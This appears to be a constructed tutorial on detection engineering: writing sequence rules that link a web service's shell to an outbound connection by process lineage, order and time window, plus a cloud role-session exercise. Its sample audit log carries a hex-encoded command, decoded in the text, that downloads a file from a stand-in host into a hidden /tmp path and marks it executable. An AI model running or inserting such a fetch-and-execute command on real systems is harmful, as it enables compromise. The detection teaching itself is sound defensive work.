## Sequence Rules: Linking Steps by Entity and Time

[Unverified] This label covers the whole unit: the logs, names, rule format, counts and code are constructed for teaching, and the code and rules have not been run against a real system.

### Advance Organizer

**Goal.** Write a rule for *service process → shell → outbound connection*, and predict which reorderings or delays make it miss.

**Refreshers**

- **Select, exclude, explain (ch05.it04):** a rule picks events, removes known benign cases, and says why a match matters.
- **Joining two streams (ch00.it07):** you pair records that share a join key and fall within a time bound.
- **Process trees (ch01.it06):** you rebuild parent-child links from shuffled events, using PID plus start time as the stable process key.

**Terms.** A **service process** is a long-running program that answers requests, such as a web application worker. A **shell** is a program that runs command lines, such as `sh` or `bash`.

**When to use this.** Use a sequence rule when each step is ordinary alone, but the steps *connected* are worth investigating.

**The progression.** We need to know *which events belong together* before asking *which came first*. We need order before asking *how far apart they may be*.

> [!question] Entry Prediction  
> A rule says: "a shell starts, then a connection leaves the same host within 60 seconds." All events below are on host `web-1` at 02:14 UTC.
>
| ID | Seconds | Event |
| --- | --- | --- |
| E1 | 05.120 | `sh` (PID 4471) starts, parent is web worker 812 |
| E2 | 05.900 | metrics agent (PID 902) connects to 10.0.0.9 |
| E3 | 07.300 | `curl` (PID 4472) starts, parent 4471 |
| E4 | 07.480 | `curl` 4472 connects to 203.0.113.50 |
| E5 | 08.000 | `sh` (PID 5120) starts, parent is `cron` (the job scheduler) |
| E6 | 09.200 | child of 5120 connects to 10.0.0.40 (backup server) |
>
> How many shell-then-connection pairs does the rule report? How many are real cause and effect with a web origin?

> [!check]- Answer & Why  
> **Four pairs:** E1→E2, E1→E4, E1→E6 and E5→E6. Only **E1→E4** is a web worker's shell leading to a connection.
>
> E5→E6 is causal but is a scheduled job. E1→E2 and E1→E6 are coincidences. Sharing a host and a minute does not make two events one story.

### Conceptual Why + Worked Example

#### Start from the raw records

These are trimmed Linux audit records. `syscall=59` is `execve` and `syscall=42` is `connect` on x86-64. An eBPF sensor could supply the same facts.

```text
type=SYSCALL msg=audit(1798164845.120:9001): arch=c000003e syscall=59 success=yes ppid=812 pid=4471 auid=4294967295 uid=33 ses=4294967295 comm="sh" exe="/usr/bin/dash"
type=EXECVE  msg=audit(1798164845.120:9001): argc=3 a0="sh" a1="-c" a2=6375726C202D6F202F746D702F2E752068747470733A2F2F3230332E302E3131332E35302F753B2063686D6F64202B78202F746D702F2E75
type=SYSCALL msg=audit(1798164847.300:9004): arch=c000003e syscall=59 success=yes ppid=4471 pid=4472 uid=33 comm="curl" exe="/usr/bin/curl"
type=SYSCALL msg=audit(1798164847.480:9005): arch=c000003e syscall=42 success=no exit=-115 ppid=4471 pid=4472 uid=33 comm="curl" exe="/usr/bin/curl"
type=SOCKADDR msg=audit(1798164847.480:9005): saddr=020001BBCB0071320000000000000000
```

- The hex `a2` decodes to `curl -o /tmp/.u https://203.0.113.50/u; chmod +x /tmp/.u`.
- `saddr` decodes to 203.0.113.50, port 443.
- `exit=-115` means "connection in progress". Programs using non-blocking sockets produce this, so **do not require `success=yes`** on `connect`.

The gateway also logged the encrypted flow. Its clock reads slightly earlier than the host's:

```text
gw start=02:14:06.900 src=192.0.2.1(NAT) dst=203.0.113.50:443 bytes_out=1140 bytes_in=48200
```

#### Step 1: Choose what links the events

A **correlation entity** is the thing that all steps must share, or be provably linked through, to count as one story.

| Candidate | Problem |
| --- | --- |
| Host | Links everything on the machine |
| User ID 33 | All web workers may share it |
| Session ID | `4294967295` means "unset", so unrelated services share it |
| PID alone | PIDs are reused, and `curl` has a different PID from `sh` |
| **Host + process lineage** | Follows who created whom |

**Lineage** means a process plus its chain of parents. The connecting process must be the shell itself *or a descendant of it*.

```mermaid
flowchart TD
    S["php-fpm worker 812<br/>web service, started yesterday"] -->|parent of| SH["sh 4471<br/>E1 at 05.120"]
    SH -->|parent of| C["curl 4472<br/>E3 at 07.300"]
    C -->|connects| D["203.0.113.50<br/>E4 at 07.480"]
    A["metrics agent 902"] -->|connects| M["10.0.0.9<br/>E2"]
    K["cron"] -->|parent of| SH2["sh 5120<br/>E5"]
    SH2 -->|child connects| B["10.0.0.40<br/>E6"]
```

Joining on lineage keeps E1→E4 and drops the coincidences. This is why collecting more logs is not enough: without process and parent fields, extra records give you more things to pair by accident.

> [!question] Checkpoint 1  
> The shell runs only `curl`, and replaces itself with it through `execve` instead of creating a child. Does a lineage link still work?

> [!check]- Answer & Why  
> **Yes.** `execve` changes the program but keeps the same process, so the PID and start time stay. The connecting process *is* the shell's process key. A rule requiring the connecting executable to be a shell would miss it.

#### Step 2: State the order

An **ordered sequence** is a rule that requires step A to happen before step B, judged by event time. The same two events in reverse do not match.

Here the order is: shell starts, then it or a descendant connects.

The service is **not** a timed step. Worker 812 started hours ago, so treat "has a web service ancestor" as a stored fact about the shell. Identify the service by executable path, not by its self-reported name.

The gateway flow reads 06.900, before the host's connect at 07.480. Cause did not run backwards: the two clocks differ. Keep the flow as supporting evidence for byte counts, not as an ordered step.

> [!question] Checkpoint 2  
> A log shows `curl` 6000 connecting at 03:00:00. At 03:00:05 a *different* web worker starts a shell. Both are suspicious. Is this a match?

> [!check]- Answer & Why  
> **No.** It fails twice: the order is reversed, and no lineage links the two. Investigate each if you like, but they are not this sequence.

#### Step 3: Bound the time

A **correlation window** $W$ is the longest event-time span allowed from the first timed step to the last.

$$
\text{match} = \text{linked} \;\text{and}\; 0 \le t_{connect} - t_{shell} \le W
$$

In our case $07.480 - 05.120 = 2.36$ seconds, so $W = 60$ seconds matches.

The window is a tradeoff. An attacker who runs `sleep 90` before `curl` escapes a 60-second window. A longer window makes the engine remember each unfinished match for longer.

> [!question] Checkpoint 3  
> Why would the rule fail if "web worker starts" were step 1 inside the 60-second window?

> [!check]- Answer & Why  
> The worker started yesterday, far more than 60 seconds before the connection. The rule would fire only for attacks shortly after a worker started.

#### Step 4: Write the rule

```yaml
name: web-service-shell-then-outbound
entity: host + process lineage
window: 60s
steps:                      # ordered
  - id: shell
    select:
      action: exec
      exe: [/usr/bin/dash, /usr/bin/bash]
      any_ancestor_exe: [/usr/sbin/php-fpm8.2]
  - id: outbound
    select:
      action: connect
      process: shell.process or a descendant
      destination: external
exclude:
  - destination: 10.0.0.25 port 25    # known mail relay, if treated as external
explain: A web service produced a shell that led to an external connection.
```

The same logic as code:

```python
SERVICES = {"/usr/sbin/php-fpm8.2"}
SHELLS = {"/usr/bin/dash", "/usr/bin/bash"}
WINDOW = 60

# parent and exe are pre-filled from a snapshot of running processes
pending = {}                      # (host, shell process) -> start time

def lineage(host, p):             # the process, then each ancestor
    while p:
        yield p
        p = parent.get((host, p))

for e in sorted(events, key=lambda e: e["time"]):   # event time order
    h, p = e["host"], e["proc"]
    if e["action"] == "fork":                       # child begins as a copy
        parent[(h, p)] = e["parent"]
        exe[(h, p)] = exe.get((h, e["parent"]))
    elif e["action"] == "exec":
        parent.setdefault((h, p), e["parent"])
        exe[(h, p)] = e["exe"]
        if e["exe"] in SHELLS and any(
                exe.get((h, a)) in SERVICES for a in lineage(h, e["parent"])):
            pending[(h, p)] = e["time"]             # step 1 matched
    elif e["action"] == "connect" and is_external(e["dest"]):
        for a in lineage(h, p):                     # self or ancestor
            start = pending.get((h, a))
            if start is not None and e["time"] - start <= WINDOW:
                print("ALERT", h, a, e["dest"])
                break
```

Storing the parent **at creation** matters. If a child is later orphaned and reparented, the original link is still recorded.

A live stream cannot be sorted once at the end. It must hold events briefly and reorder them by event time, or a late shell record will arrive after its connection and the match is lost.

#### Step 5: See what linking buys

Suppose a larger constructed log set holds exactly one real attack chain.

| Rule | Matches | True | Precision |
| --- | --- | --- | --- |
| Same host, 60 s | 40 | 1 | $1/40 = 2.5\%$ |
| Lineage + web ancestor + external | 2 | 1 | $1/2 = 50\%$ |

The rule names no IP address or file hash, so changing those does not break it. It can still be evaded by changing the *behavior*.

#### How real engines express this

- Elastic's query language, EQL, has a `sequence` form that lists events in ascending time order, with `maxspan` limiting the timespan. [elastic](https://www.elastic.co/kr/guide/en/elasticsearch/reference/current/eql.html)[elastic](https://www.elastic.co/docs/explore-analyze/query-filter/languages/eql)
- The Sigma 2.0 rule format separates `temporal` (same time span) from `temporal_ordered` (specified order). Check your backend: Security Onion, for example, rejects `temporal_ordered`. [graylog](https://graylog.org/?p=32529)[docs.securityonion.net](https://docs.securityonion.net/en/3/dev/sigma/)

Linking by equal field values is not the same as "descendant at any depth". For that you need an ancestor list on each event, or code that walks the tree.

### Faded Example: Cloud Role Sequence

**Target:** a user's long-term key assumes a role, then the resulting session creates a new access key (cloud-side persistence). All times are 2026-12-25 UTC.

| Record | Time | Event | Caller key (type) | Other fields |
| --- | --- | --- | --- | --- |
| R1 | 02:31:40 | `CreateAccessKey` | `ASIA-B` (role session) | target user `backup-svc` |
| R2 | 02:20:11 | `AssumeRole` | `AKIA-A` (IAM user `ci-bot`) | issued `ASIA-B`, expires 03:20:11 |
| R3 | 02:25:00 | `CreateAccessKey` | `ASIA-C` (role session) | target user `app-reader` |
| R4 | 02:24:58 | `AssumeRole` | `ASIA-R` (role session of rotation job) | issued `ASIA-C` |

The key names are shortened placeholders.

> [!question] Fill the blanks
>
> 1. **Entity:** `create.userIdentity.accessKeyId` equals `________`.
> 2. **Order:** `t_create ____ t_assume`.
> 3. **Window:** `________`, because `________`.
> 4. Which record pair alerts?
> 5. `ASIA-B` assumes a second role, receives `ASIA-D`, and `ASIA-D` creates the key. Does your rule fire?

> [!check]- Answer & Why
>
> 1. `assume.responseElements.credentials.accessKeyId`. The issued key ties the action to that exact session. Role name is shared by many sessions, and the session name is chosen by the caller.
> 2. $t_{create} \ge t_{assume}$. These cloud timestamps have one-second resolution, so allow equality.
> 3. Until the issued credential expires (here 60 minutes). That key cannot be used successfully afterwards. A shorter window can only lose matches.
> 4. **R2→R1**, a gap of 11 min 29 s. R4→R3 fails step 1 because the caller is not an IAM user's long-term key.
> 5. **No.** The action carries `ASIA-D`. Keep a lookup from each issued key back to its origin (`ASIA-D → ASIA-B → AKIA-A`) and extend the expiry to the newest key's. That follows role chaining.

### Boundary Conditions & Failure Modes

| Change | Why the Linux rule misses | Response |
| --- | --- | --- |
| Connect first, then shell | Order is reversed | Add a second ordered rule |
| Delay longer than $W$ | Window expires | Widen it, within memory limits |
| No shell used | Step 1 never occurs | Separate rule for the behavior |
| Command output returns in the web reply | No outbound connection | Alert on the web-to-shell link itself |
| Attacker plants a scheduled job that connects | `cron` is the parent, so lineage breaks | Link through the written file |
| Lost events or sensor gap | A step or parent link is missing | Monitor coverage, and record the gap |
| Events arrive late | Engine has already moved on | Hold and reorder by event time |

A match is a lead with a scope: one process tree and one destination. It is not by itself a reason to power off the host, which would destroy live process and connection evidence.

### Exit Check (Unassisted Problem & Transfer)

> [!question] Problem 1  
> A Java web service (PID 1200, running for days) is on host `app-2`. All times are 10:00 UTC unless shown.
>
| ID | Time | Event |
| --- | --- | --- |
| A | 00.200 | `python3` (PID 3301) starts, parent 1200 |
| B | 01.000 | PID 3301 connects to 198.51.100.23 |
| C | 01.050 | PID 3301 runs `execve` on `bash` |
| D | 09.000 | `id` (PID 3310) starts, parent 3301 |
| F | 09:59:59.400 | gateway flow to 198.51.100.23, shared NAT source |
>
> Host and gateway clocks may differ by 2 seconds. The Java path is in `SERVICES`.
>
> 1. Does the worked rule fire?
> 2. Write the entity, steps, order and window for a rule that does.
> 3. Should F be a required step?
> 4. If C came 5 minutes after B, what happens? Services make 20 external connections per second. How many unfinished matches are held with a 60 s window, and with 600 s?

> [!check]- Answer & Why
>
> 1. **No.** C matches the shell step, but the only connection (B) came before it.
> 2. **Entity:** host plus process lineage. **Step 1:** external `connect` by a process with a web service ancestor. **Step 2:** `exec` of a shell by that process or a descendant. **Order:** connect, then shell. **Window:** for example 60 s. Here the gap is 0.05 s.
> 3. **No.** The shared NAT address does not identify the host or process. F appears 0.8 s before A, which is within clock uncertainty. Keep it as supporting evidence.
> 4. A 60 s window misses the 5-minute delay. Holding one entry per connection gives $20 \times 60 = 1{,}200$ entries, or $20 \times 600 = 12{,}000$ with 600 s. The longer window catches it at ten times the memory.
>
> This second rule may match legitimate services that call an external system and then run a script. Exclude only verified, narrow cases.

> [!question] Problem 2 (Transfer)  
> On `db-1`, an audit file watch shows `/home/deploy/.ssh/authorized_keys` written on 22 December by a shell descended from a web service. On 24 December, the SSH server logs an accepted public-key login for `deploy`, with a key fingerprint, from an unfamiliar address.
>
> Choose the entity, order and window. How strong is the link?

> [!check]- Answer & Why  
> **Entity:** host plus the account whose key file changed. Process lineage cannot work, because the login is a new process under the SSH server.
>
> **Order:** file write, then login.
>
> **Window:** days or longer. This key has no built-in expiry like the cloud credential, and the attacker chooses when to return.
>
> **Strength:** weak. The watch shows *which file* changed, not *which key* was added. Compare the login fingerprint with the file's newly added keys. A match makes the link strong. Without the earlier file contents, state that gap.

### Retention Anchors

**Decision triggers**

- "Each step is normal, the combination is not" → consider a sequence.
- "What exactly makes these the same story?" → choose the entity first.

**Invariants**

- A sequence needs a **link**, an **order** and a **window**.
- Order uses event time, with allowance for clock differences across sources.
- Long-running context, such as a service ancestor, is stored state rather than a timed step.

**Error traps**

- Two suspicious events on one host are not automatically a sequence.
- Reordering, delay or a changed parent can defeat an otherwise correct rule.
- No alert does not prove no attack.
